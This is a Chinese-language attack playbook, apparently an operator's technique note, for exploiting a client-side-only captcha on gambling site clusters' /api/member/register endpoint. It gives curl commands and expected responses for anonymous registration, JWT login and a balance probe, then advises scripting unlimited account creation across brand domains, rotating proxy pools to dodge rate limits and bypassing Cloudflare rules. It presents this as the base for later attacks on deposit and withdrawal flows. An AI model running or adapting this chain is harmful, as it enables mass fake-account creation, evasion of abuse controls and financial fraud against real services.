# 会员注册「验证码不校验」→ 匿名自注册拿 JWT Bearer（博彩站群自研 /api 会员端）

## 0. 指纹 / 适用面
- 目标形态：博彩/资金盘站群，主站为 SPA（`/` 返回 HTML，引用 `/js/index-ui.js` 等 bundle），API 走 `/api/*` JSON，返回体统一信封 `{"status":"success","code":200,...}`。
- 同一站群多个品牌域名（如 .com / .shop / .top）共用同一后端与同一套 `/api`、同一后台入口 `/admin`；打一个即等于打全部。
- 前置：仅需能 HTTP(S) 访问主站；**无需账号、无需 Cookie、无验证码**。Cloudflare 前置时带正常浏览器 UA 即可；工作机有透明代理/fake-ip 时加 `--noproxy '*'` 直连。

## 1. 关键判据来源（先读前端，省一轮试错）
拉注册页前端 bundle 并搜验证码相关逻辑：
```bash
curl -sS --noproxy '*' -A "Mozilla/5.0" https://target182.example.com/js/index-ui.js -o index-ui.js
grep -nE "captcha|验证码|防刷" index-ui.js
```
- 典型结论：4 位验证码只由 canvas 在**前端**绘制/比对，JavaScript 里明确写着「本验证码为前端防刷闸门，绝不向 /api/member/register 提交 captcha/key」——即服务端从来没有验证码校验逻辑，这不是风控偶尔放行，而是**结构性缺失**。
- 若前端确有此注释/逻辑，可跳过取码直接打注册接口。

## 2. 匿名注册（不带任何验证码字段）
```bash
curl -sS --noproxy '*' -X POST "https://target182.example.com/api/member/register" \
 -H 'Content-Type: application/json' \
 -H 'Origin: https://target182.example.com' \
 -H 'User-Agent: Mozilla/5.0' \
 --data '{
 "name":"t6600114629",
 "phone":"6600114629",
 "password":"Abc12345",
 "password_confirmation":"Abc12345",
 "qk_pwd":"123456",
 "register_site":"https://target182.example.com",
 "is_mobile":1,
 "lang":"th",
 "currency":"THB",
 "dial_code":"66"
 }'
```
- 成功判据：HTTP 200，`{"status":"success","code":200,"message":"การลงทะเบียนสำเร็จ","token":"eyJ..."}`。
- 字段说明（实测可用）：
 - `name`/`phone`：泰国区号形态，`name` 常见为 `t` + 手机号；`dial_code:"66"`、`phone` 为 10 位本地号（去掉 0）。
 - `qk_pwd`：资金/取款密码（4~6 位数字），后续绑钱包/提现会用到。
 - `lang:"th"`、`currency:"THB"`：决定站内语言与法币口径。
 - `register_site`：站群下发站点，一般填当前 Host；换品牌域时改这里。
 - 响应里的 `token` 已是一个可用 JWT，可直接当 Bearer 用。

## 3. 登录换 access_token（显式取标准 token 对）
```bash
curl -sS --noproxy '*' -X POST "https://target182.example.com/api/member/login" \
 -H 'Content-Type: application/json' -A "Mozilla/5.0" \
 --data '{"name":"t6600114629","password":"Abc12345"}'
```
- 成功判据：200 `{"status":"success","code":200,"access_token":"eyJ...","token_type":"bearer","expires_in":3600}`。
- `Authorization: Bearer <access_token>` 即登录态，有效期 1h。

## 4. 验证登录态真实生效（余额探针）
```bash
TOKEN=<access_token 或注册返回的 token>
curl -sS --noproxy '*' "https://target182.example.com/api/payment/balance" \
 -H "Authorization: Bearer $TOKEN" -A "Mozilla/5.0"
```
- 期望：200 `{"status":"success","data":{"main_balance":0,"game_wallets":[],"currency":"THB"}}`。
- `main_balance` 能读出（新号为 0）即证明 token 有效且后端鉴权链路正常 —— 这一步是后续资金接口（充值/提现/绑钱包/转账）测试的基线。

## 5. 批量/多站群复用
- 换品牌域只改 Host、`Origin`/`register_site`，其余字段不变；`name`/`phone` 用递增或随机手机号即可无限量开号。
- 建议脚本化：注册→登录→余额探针写成一条链，产出 `(name, password, qk_pwd, access_token)` 台账，供后续资金链路使用。
- 有 IP 风控/限流时用代理池轮换出口；注册页无图形码，故无需 OCR/滑块破解成本。

## 6. 失败常见原因
- **403/Cloudflare 1020 或 5xx**：缺 `Origin`/`User-Agent` 被 Cloudflare 规则拦；补浏览器 UA + 正确 Host/Origin，或换出口。
- **手机号已存在**：同一 `name`/`phone` 重复 → 改号（递增或随机），`password` 不变也可。
- **返回验证码相关错误**：说明该品牌实例是另版前端（真挂了服务端 captcha）——回到第 1 步读 bundle，确认注册接口实际需要的字段，别盲试。
- **token 401**：注册返回的 `token` 与 login 的 `access_token` 字段不同，注意别混用；`expires_in=3600` 过期后重登。
- **余额接口 302/HTML**：token 没带对（缺 `Bearer ` 前缀）或被重定向到登录页 → 检查 Header 拼写。

## 7. 定位
这是 medium 级「防护缺失」，单独不构成资金损失，价值在于：把「人机验证 + 实名 + 邀请码」三重注册门槛压成 0，使登录态账号可无限量产，是后续绑钱包（USDT TRC20）/充值/提现资金链路的**基础入口**。资金落袋仍需另行打穿提现侧，本条目只负责稳定拿到可用登录态。